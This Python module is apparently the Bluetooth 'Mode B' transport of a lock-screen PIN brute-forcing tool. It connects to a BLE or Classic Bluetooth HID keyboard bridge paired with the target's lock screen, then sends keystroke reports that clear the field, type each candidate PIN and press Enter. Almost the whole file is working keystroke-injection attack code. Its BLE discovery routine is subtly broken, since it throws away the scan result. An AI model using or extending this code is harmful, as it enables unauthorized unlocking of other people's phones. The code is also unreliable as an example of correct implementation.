"""Mode B: Bluetooth HID keyboard reports via bleak (BLE) or pybluez (Classic).

Important platform reality: stock Android cannot expose Termux as a Bluetooth
HID *keyboard* from a BLE central role. This mode therefore drives a Bluetooth
HID peripheral (for example a Pico W / nRF52 flashed with BLE HID keyboard
service) that the target pairs with from its lock screen, or a Classic HID
keyboard bridge reachable over L2CAP. If neither is available, probe() reports
unavailable and the detector falls back to Mode C or Mode D.
"""

from __future__ import annotations

import asyncio
import time
from typing import Any, Optional

from config import (
    BLE_CONNECT_TIMEOUT,
    BLE_HID_CONTROL_UUID,
    BLE_HID_PROTOCOL_UUID,
    BLE_HID_REPORT_UUID,
    BLE_HID_SERVICE_UUID,
    BLE_SCAN_TIMEOUT,
    HID_BACKSPACE,
    HID_ENTER,
    HID_KEYCODES,
    MODE_BLUETOOTH,
)
from transports.base import AttemptResult, Outcome, ProbeResult, Transport

try:
    from bleak import BleakClient, BleakScanner
except ImportError:  # pragma: no cover - optional Mode B dependency
    BleakClient = None
    BleakScanner = None

try:
    import bluetooth as pybluez  # type: ignore[import-not-found]
except ImportError:  # pragma: no cover - optional Classic HID dependency
    pybluez = None


class BluetoothHIDError(RuntimeError):
    """Raised when Bluetooth HID setup or report delivery fails."""


def hid_report(keycode: int, modifier: int = 0) -> bytes:
    """Build an 8-byte USB HID boot keyboard report."""
    return bytes([modifier, 0x00, keycode, 0, 0, 0, 0, 0])


def pin_key_reports(pin: str) -> list[bytes]:
    """Build press/release HID reports for a PIN, CLEAR, and ENTER."""
    reports: list[bytes] = []
    for _ in range(16):
        reports.extend([hid_report(HID_BACKSPACE), hid_report(0)])
    for digit in pin:
        if digit not in HID_KEYCODES:
            raise ValueError(f"Non-digit in PIN: {digit!r}")
        reports.extend([hid_report(HID_KEYCODES[digit]), hid_report(0)])
    reports.extend([hid_report(HID_ENTER), hid_report(0)])
    return reports


class BluetoothHIDTransport(Transport):
    """Deliver HID keyboard reports to a paired Bluetooth HID bridge.

    Args:
        address: Optional BLE MAC address or Classic BD_ADDR of the bridge.
        scan_timeout: Seconds spent scanning for HID-service peripherals.
        classic: Use Classic Bluetooth L2CAP HID interrupt channel (PSM 18)
                 instead of BLE GATT.
        hold_seconds: Delay between key press and release reports.
    """

    mode = MODE_BLUETOOTH
    name = "Bluetooth HID"
    can_detect_success = False

    def __init__(
        self,
        address: Optional[str] = None,
        scan_timeout: float = BLE_SCAN_TIMEOUT,
        classic: bool = False,
        hold_seconds: float = 0.03,
    ) -> None:
        self.address = address
        self.scan_timeout = scan_timeout
        self.classic = classic
        self.hold_seconds = hold_seconds
        self._client: Any = None
        self._report_char: Optional[str] = None
        self._l2cap: Any = None

    def _discover_ble(self) -> Optional[str]:
        """Scan for a BLE peripheral advertising the HID service."""
        if BleakScanner is None:
            return None
        if self.address:
            return self.address

        async def scan() -> Optional[str]:
            devices = await BleakScanner.discover(timeout=self.scan_timeout)
            for device in devices:
                services = [str(u).lower() for u in (device.metadata or {}).get(
                    "uuids", []
                )]
                if BLE_HID_SERVICE_UUID.lower() in services:
                    return device.address
            return None

        try:
            asyncio.run(scan())
        except Exception:
            return None
        return None

    def probe(self) -> ProbeResult:
        """Check whether a usable BLE or Classic HID bridge is reachable."""
        if self.classic:
            if pybluez is None:
                return ProbeResult(
                    mode=self.mode, name=self.name, available=False,
                    detail="--bt-classic needs pybluez; install it or use BLE/USB HID.",
                    priority=70,
                )
            if not self.address:
                try:
                    devices = pybluez.find_devices()
                except Exception as exc:
                    return ProbeResult(
                        mode=self.mode, name=self.name, available=False,
                        detail=f"Classic Bluetooth scan failed: {exc}", priority=70,
                    )
                self.address = devices[0][0] if devices else None
            if not self.address:
                return ProbeResult(
                    mode=self.mode, name=self.name, available=False,
                    detail="No Classic Bluetooth HID address found.", priority=70,
                )
            return ProbeResult(
                mode=self.mode, name=self.name, available=True,
                detail=f"Classic HID bridge {self.address} (L2CAP PSM 18)",
                priority=70, extras={"address": self.address},
            )

        if BleakClient is None:
            return ProbeResult(
                mode=self.mode, name=self.name, available=False,
                detail="bleak not installed; pip install -r requirements-bluetooth.txt "
                       "(or use Mode C / Mode D).",
                priority=70,
            )
        try:
            address = self._discover_ble()
        except Exception as exc:
            return ProbeResult(
                mode=self.mode, name=self.name, available=False,
                detail=f"BLE scan unavailable on this device: {exc}", priority=70,
            )
        if not address:
            return ProbeResult(
                mode=self.mode, name=self.name, available=False,
                detail="No BLE HID peripheral found. Pair a BLE HID keyboard bridge "
                       "with the target from its lock screen, or pass --ble-address.",
                priority=70,
            )
        self.address = address
        return ProbeResult(
            mode=self.mode, name=self.name, available=True,
            detail=f"BLE HID peripheral {address}",
            priority=70, extras={"address": address},
        )

    def prepare(self) -> None:
        """Open the BLE GATT report characteristic or Classic L2CAP channel."""
        if not self.address:
            result = self.probe()
            if not result.available or not self.address:
                raise BluetoothHIDError(result.detail)

        if self.classic:
            if pybluez is None:
                raise BluetoothHIDError("pybluez is required for Classic HID.")
            try:
                self._l2cap = pybluez.BluetoothSocket(pybluez.L2CAP)
                self._l2cap.connect((self.address, 18))
            except Exception as exc:
                raise BluetoothHIDError(f"L2CAP HID connect failed: {exc}") from exc
            return

        if BleakClient is None:
            raise BluetoothHIDError("bleak is required for BLE HID.")

        async def connect() -> tuple[Any, str]:
            client = BleakClient(self.address, timeout=BLE_CONNECT_TIMEOUT)
            await client.connect()
            services = client.services
            report_char: Optional[str] = None
            for service in services:
                if BLE_HID_SERVICE_UUID.lower() not in str(service.uuid).lower():
                    continue
                for char in service.characteristics:
                    if BLE_HID_REPORT_UUID.lower() in str(char.uuid).lower():
                        report_char = char.handle if hasattr(char, "handle") else char.uuid
                        break
                # Switch to boot protocol mode if the peripheral exposes it.
                for char in service.characteristics:
                    if BLE_HID_PROTOCOL_UUID.lower() in str(char.uuid).lower():
                        try:
                            await client.write_gatt_char(char, b"\x00")
                        except Exception:
                            pass
            if report_char is None:
                await client.disconnect()
                raise BluetoothHIDError("Peripheral does not expose HID report 0x2A4D.")
            # HID Control Point: suspend then resume to reset report state.
            for char in services:
                for c in char.characteristics:
                    if BLE_HID_CONTROL_UUID.lower() in str(c.uuid).lower():
                        try:
                            await client.write_gatt_char(c, b"\x00")
                        except Exception:
                            pass
            return client, str(report_char)

        self._client, self._report_char = asyncio.run(connect())

    def _send_reports(self, reports: list[bytes]) -> None:
        """Transmit HID reports over the active channel."""
        if self.classic:
            if self._l2cap is None:
                raise BluetoothHIDError("Classic L2CAP channel not open.")
            for report in reports:
                self._l2cap.send(report)
                time.sleep(self.hold_seconds)
            return
        if self._client is None or self._report_char is None:
            raise BluetoothHIDError("BLE HID client not connected.")

        async def write_all() -> None:
            for report in reports:
                await self._client.write_gatt_char(self._report_char, report)
                await asyncio.sleep(self.hold_seconds)

        asyncio.run(write_all())

    def send_pin(self, pin: str) -> AttemptResult:
        """Send CLEAR + digits + ENTER as HID keyboard reports."""
        start = time.monotonic()
        try:
            self._send_reports(pin_key_reports(pin))
            return AttemptResult(
                Outcome.FAILURE,
                "Bluetooth HID reports sent (no target feedback)",
                time.monotonic() - start,
            )
        except (BluetoothHIDError, OSError, ValueError) as exc:
            return AttemptResult(Outcome.ERROR, str(exc), time.monotonic() - start)

    def close(self) -> None:
        """Disconnect BLE or Classic HID handles."""
        if self._client is not None:
            try:
                asyncio.run(self._client.disconnect())
            except Exception:
                pass
            self._client = None
        if self._l2cap is not None:
            try:
                self._l2cap.close()
            except Exception:
                pass
            self._l2cap = None
